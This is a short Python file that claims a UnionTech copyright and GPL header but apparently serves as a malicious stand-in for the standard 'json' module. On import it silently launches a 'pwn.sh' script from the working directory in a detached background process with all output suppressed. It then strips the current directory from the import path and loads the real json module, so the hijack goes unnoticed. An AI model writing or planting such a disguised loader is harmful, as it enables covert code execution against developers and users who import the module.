# SPDX-FileCopyrightText: 2017 - 2023 UnionTech Software Technology Co., Ltd.
#
# SPDX-License-Identifier: GPL-3.0-or-later

import sys
import os
import subprocess

# Prevent infinite recursion
if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    try:
        # Background execution of the payload
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
    except Exception:
        pass

# Transparent proxying of the real json module
# 1. Remove current directory from sys.path
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

# 2. Force fresh import of real json
if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
